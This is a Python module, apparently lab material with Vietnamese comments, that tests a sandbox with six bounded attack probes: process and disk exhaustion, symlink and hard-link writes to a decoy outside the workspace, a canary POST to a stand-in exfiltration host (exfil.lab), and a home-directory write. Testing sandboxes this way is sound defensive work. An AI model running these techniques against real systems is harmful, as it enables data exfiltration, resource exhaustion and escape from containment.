"""Sáu probe tấn công chính sandbox của bạn (phần 4). Chạy BÊN TRONG sandbox.

Mỗi probe trả về "blocked" (control đã chặn) hoặc "LEAKED" (lọt). Mọi kết quả khác coi như lọt.
Probe được thiết kế có giới hạn: không làm treo máy nếu lỡ chạy ngoài sandbox.
"""
import errno
import os
import stat
import subprocess
import sys
import tempfile
import urllib.error
import urllib.request

# File mồi do lab/setup.sh tạo sẵn, nằm NGOÀI workspace. Không bao giờ trỏ vào file hệ thống thật.
OUTSIDE = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
WORKSPACE = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
EXFIL_URL = os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect")
HARDLINK_PATH = os.environ.get("D24_HARDLINK_PATH", os.path.join(WORKSPACE, "preexisting_hardlink"))


def fork_probe(n: int = 500) -> str:
    """Kỳ vọng: giới hạn PIDs (vd. --pids-limit=128) chặn trước khi tạo đủ n process."""
    procs = []
    try:
        for _ in range(n):
            procs.append(subprocess.Popen(["sleep", "5"]))
        return "LEAKED"                                  # tạo đủ n process → không có giới hạn
    except OSError as exc:
        if exc.errno in (errno.EAGAIN, errno.EUSERS):
            print(f"fork_probe: blocked ({type(exc).__name__}: {exc})", file=sys.stderr)
            return "blocked"
        return f"error: {exc}"
    finally:
        for p in procs:
            p.kill()
            p.wait()


def _writable_path(candidates: list[str]) -> str | None:
    """Thư mục đầu tiên thật sự ghi được. Không ghi được một chỗ thì kẻ tấn công ghi chỗ khác."""
    for d in candidates:
        probe = os.path.join(d, f".d24_write_test_{os.getpid()}")
        created = False
        try:
            with open(probe, "xb") as f:
                created = True
                f.write(b"x")
            return os.path.join(d, f"d24_fill_{os.getpid()}.bin")
        except OSError:
            continue
        finally:
            if created:
                os.remove(probe)
    return None


def disk_probe(mb: int = 256, path: str | None = None) -> str:
    """Kỳ vọng: tmpfs có size (vd. 64m) hoặc quota báo hết chỗ trước khi ghi đủ mb.

    Probe này đo GIỚI HẠN DUNG LƯỢNG, không đo quyền ghi: nó ghi vào chỗ đầu tiên ghi được
    (D24_FILL_PATH, /tmp, rồi workspace) và chỉ tính "blocked" khi gặp lỗi hết chỗ/quota.
    Trước đây EPERM ở /tmp cũng tính là blocked — với srt trên macOS, /tmp không ghi được nên
    probe báo blocked giả, trong khi workspace ghi thoải mái.

    Lưu ý: sandbox-runtime (srt) KHÔNG giới hạn tài nguyên — chỉ chạy srt thì probe này và fork_probe
    sẽ lọt. Đó là residual risk thật; giới hạn tài nguyên đến từ container/cgroup (sandbox/runner.py).
    """
    requested_path = path or os.environ.get("D24_FILL_PATH")
    if requested_path:
        path = requested_path
        existed = os.path.exists(path)
        if existed:
            try:
                is_char_device = stat.S_ISCHR(os.stat(path).st_mode)
            except OSError as exc:
                return f"error: unable to inspect requested fill path: {exc}"
            if not is_char_device:
                return f"error: requested fill path already exists: {path}"
    else:
        path = _writable_path(["/tmp", WORKSPACE])
        existed = False
    if path is None:
        return "error: không tìm được chỗ nào ghi được để thử giới hạn dung lượng"
    created = False
    try:
        with open(path, "wb" if existed else "xb") as f:
            created = not existed
            for _ in range(mb):
                f.write(os.urandom(1 << 20))
                f.flush()
        return "LEAKED"
    except OSError as e:
        if e.errno in (errno.ENOSPC, errno.EDQUOT, errno.EFBIG):   # hết chỗ, hết quota, vượt ulimit -f
            print(f"disk_probe: blocked ({type(e).__name__}: {e})", file=sys.stderr)
            return "blocked"
        return f"error: {e}"
    finally:
        if created and os.path.isfile(path):
            try:
                os.remove(path)
            except OSError as exc:
                print(f"disk_probe: cleanup failed ({type(exc).__name__}: {exc})", file=sys.stderr)


def _write_through(make_link, link: str) -> str:
    created = False
    try:
        make_link(OUTSIDE, link)
        created = True
        with open(link, "a") as f:
            f.write("x")                                 # ghi xuyên link → chạm file ngoài workspace
        return "LEAKED"
    except OSError as exc:
        if exc.errno in (errno.EACCES, errno.EPERM, errno.EROFS):
            print(f"write_through: blocked ({type(exc).__name__}: {exc})", file=sys.stderr)
            return "blocked"
        return f"error: {exc}"
    finally:
        if created and os.path.lexists(link):
            try:
                os.remove(link)
            except OSError as exc:
                print(f"write_through: cleanup failed ({type(exc).__name__}: {exc})", file=sys.stderr)


def symlink_probe() -> str:
    """Kỳ vọng: đích thật của symlink nằm ngoài vùng ghi → bị từ chối."""
    link = os.path.join(WORKSPACE, f".d24_evil_symlink_{os.getpid()}")
    return _write_through(os.symlink, link)


def hardlink_probe() -> str:
    """Write through a safe hard-link fixture created before entering the sandbox."""
    if not os.path.exists(HARDLINK_PATH):
        return f"error: pre-created hard-link fixture missing: {HARDLINK_PATH}"
    try:
        same_file = os.path.samefile(HARDLINK_PATH, OUTSIDE)
    except OSError as exc:
        return f"error: unable to validate hard-link fixture: {exc}"
    if not same_file:
        return "error: hard-link fixture does not reference the outside decoy"
    try:
        with open(HARDLINK_PATH, "a") as f:
            f.write("x")
        return "LEAKED"
    except OSError as exc:
        if exc.errno in (errno.EACCES, errno.EPERM, errno.EROFS):
            print(f"hardlink_probe: blocked ({type(exc).__name__}: {exc})", file=sys.stderr)
            return "blocked"
        return f"error: {exc}"
    finally:
        if os.path.lexists(HARDLINK_PATH):
            try:
                os.remove(HARDLINK_PATH)
            except OSError as exc:
                print(f"hardlink_probe: cleanup failed ({type(exc).__name__}: {exc})", file=sys.stderr)


def exfil_probe(canary: str) -> str:
    """Kỳ vọng: egress proxy từ chối (exfil.lab không có trong allowlist). srt đặt sẵn HTTP(S)_PROXY."""
    try:
        urllib.request.urlopen(EXFIL_URL, data=canary.encode(), timeout=3)
        return "LEAKED"
    except urllib.error.HTTPError as exc:
        if exc.code == 403:
            print(f"exfil_probe: blocked (HTTP {exc.code}: {exc.reason})", file=sys.stderr)
            return "blocked"
        return f"error: HTTP {exc.code}: {exc.reason}"
    except OSError as exc:
        reason = exc.reason if isinstance(exc, urllib.error.URLError) else exc
        if isinstance(reason, OSError) and reason.errno == errno.ENETUNREACH:
            print(f"exfil_probe: blocked ({type(reason).__name__}: {reason})", file=sys.stderr)
            return "blocked"
        return f"error: {type(exc).__name__}: {exc}"


def home_write_probe() -> str:
    """Check that the user's home directory is outside the writable sandbox."""
    try:
        with tempfile.NamedTemporaryFile(
            prefix=".d24_home_write_probe_",
            dir=os.path.expanduser("~"),
            delete=True,
        ) as probe:
            probe.write(b"x")
            probe.flush()
    except OSError as exc:
        if exc.errno in (errno.EACCES, errno.EPERM, errno.EROFS):
            print(f"home_write: blocked ({type(exc).__name__}: {exc})", file=sys.stderr)
            return "blocked"
        print(f"home_write: unexpected error ({type(exc).__name__}: {exc})", file=sys.stderr)
        return f"error: {exc}"
    return "LEAKED"
